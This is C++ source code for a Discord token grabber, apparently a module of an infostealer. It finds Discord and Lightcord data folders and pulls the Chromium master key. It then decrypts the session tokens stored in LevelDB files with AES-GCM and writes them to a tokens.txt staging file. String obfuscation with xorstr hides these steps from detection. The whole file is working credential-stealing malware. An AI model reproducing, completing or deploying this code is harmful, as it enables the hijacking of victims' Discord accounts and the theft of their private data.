#include "messenger/discord_grabber.h"
#include <iostream>
#include <fstream>
#include <regex>
#include <vector>
#include <filesystem>
#include <unordered_set>
#include "xorstr.h"
#include "crypto/crypto_utils.h"
#include "utils/zc_utils.h"

namespace fs = std::filesystem;

void DiscordGrabber::grabAll(const std::string& basePath) {
    std::string roaming = zc_utils::getEnvVar("APPDATA");
    std::string local = zc_utils::getEnvVar("LOCALAPPDATA");

    // Определяем цели
    std::vector<DiscordConfig> targets = {
        { xorstr("Discord"), roaming + xorstr("\\discord") },
        { xorstr("Discord Canary"), roaming + xorstr("\\discordcanary") },
        { xorstr("Discord PTB"), roaming + xorstr("\\discordptb") },
        { xorstr("Lightcord"), roaming + xorstr("\\Lightcord") }
    };

    // Множество для хранения уникальных токенов (чтобы не было дублей)
    std::unordered_set<std::string> uniqueTokens;

    // Проходим по всем клиентам и собираем токены в память
    for (const auto& target : targets) {
        if (fs::exists(target.path)) {
            processDiscord(target, uniqueTokens);
        }
    }

    // ТОЛЬКО ЕСЛИ нашли токены -> создаем папку и пишем файл
    if (!uniqueTokens.empty()) {
        std::string discordDir = basePath + xorstr("\\Discord");

        // Создаем папку
        if (!fs::exists(discordDir)) {
            if (!fs::create_directory(discordDir)) return;
        }

        std::ofstream outFile(discordDir + xorstr("\\tokens.txt"));
        if (outFile.is_open()) {
            for (const auto& token : uniqueTokens) {
                outFile << token << "\n";
            }
            outFile.close();
        }
    }
}

void DiscordGrabber::processDiscord(const DiscordConfig& config, std::unordered_set<std::string>& uniqueTokens) {
    std::string localStatePath = config.path + xorstr("\\Local State");
    std::string levelDbPath = config.path + xorstr("\\Local Storage\\leveldb");

    if (!fs::exists(localStatePath) || !fs::exists(levelDbPath)) return;

    std::vector<BYTE> masterKey = get_master_key_chromium(localStatePath);
    if (masterKey.empty()) return;

    scanLevelDB(levelDbPath, masterKey, uniqueTokens);
}

void DiscordGrabber::scanLevelDB(const std::string& levelDbPath, const std::vector<unsigned char>& masterKey, std::unordered_set<std::string>& uniqueTokens) {
    std::regex token_regex(xorstr("dQw4w9WgXcQ:[^\"]*"));

    try {
        for (const auto& entry : fs::directory_iterator(levelDbPath)) {
            if (!entry.is_regular_file()) continue;

            std::string filename = entry.path().filename().string();

            if (filename.find(xorstr(".ldb")) == std::string::npos &&
                filename.find(xorstr(".log")) == std::string::npos) {
                continue;
            }

            std::ifstream file(entry.path(), std::ios::binary);
            if (!file.is_open()) continue;

            std::string content((std::istreambuf_iterator<char>(file)), std::istreambuf_iterator<char>());

            auto words_begin = std::sregex_iterator(content.begin(), content.end(), token_regex);
            auto words_end = std::sregex_iterator();

            for (std::sregex_iterator i = words_begin; i != words_end; ++i) {
                std::smatch match = *i;
                std::string match_str = match.str();

                if (match_str.length() > 12) {
                    std::string b64_encrypted = match_str.substr(12);
                    std::vector<BYTE> encrypted = base64_decode(b64_encrypted);

                    if (!encrypted.empty()) {
                        std::string token = AESGCMDecrypt(encrypted, masterKey);

                        if (!token.empty()) {
                            bool is_valid_char = true;
                            for (char c : token) {
                                if (!isprint(static_cast<unsigned char>(c))) {
                                    is_valid_char = false;
                                    break;
                                }
                            }

                            if (is_valid_char && token.length() > 20) {
                                // Добавляем в множество (дубликаты отсеются сами)
                                uniqueTokens.insert(token);
                            }
                        }
                    }
                }
            }
        }
    }
    catch (...) {}
}